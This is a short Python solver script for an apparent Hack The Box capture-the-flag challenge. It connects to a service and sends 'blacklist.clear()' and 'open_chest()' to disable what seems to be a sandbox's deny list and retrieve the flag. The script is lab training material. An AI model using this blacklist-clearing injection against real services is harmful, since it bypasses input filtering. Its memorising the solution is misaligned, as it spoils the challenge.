import socket
import re
import sys
import os

PROMPT = "The chest lies waiting..."
FLAG_RGX = r"(HTB{.*})"

def send(s: socket.socket, cmd: str):
    s.sendall(f"{cmd}\n".encode())

def read_buffer_until(s: socket.socket, end_str: str):
    buffer = b""
    while not buffer.endswith(end_str.encode()):
        chunk = s.recv(1)
        if not chunk:
            raise ConnectionError("Connection closed")
        buffer += chunk
    return buffer

def connect(host: str, port: str):    
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.connect((host, int(port)))

        # Skip initial banner
        read_buffer_until(s, PROMPT)

        send(s, "blacklist.clear()")
        send(s, "open_chest()")

        # We know that's the end of the flag
        buf = read_buffer_until(s, "}")
        decoded = buf.decode("utf-8")
        matches = re.search(FLAG_RGX, decoded)
        if matches:
            return matches.group(1)
        else:
            return None


def main():
    host = os.environ.get('HOST')
    port = os.environ.get('PORT')

    if not host or not port:
        print("HOST and PORT are required")
        sys.exit(1)

    flag = connect(host, port)
    if flag is None:
        print("Flag wasn't returned")
    else:
        print(f"Got flag {flag}")

if __name__ == "__main__":
    main()
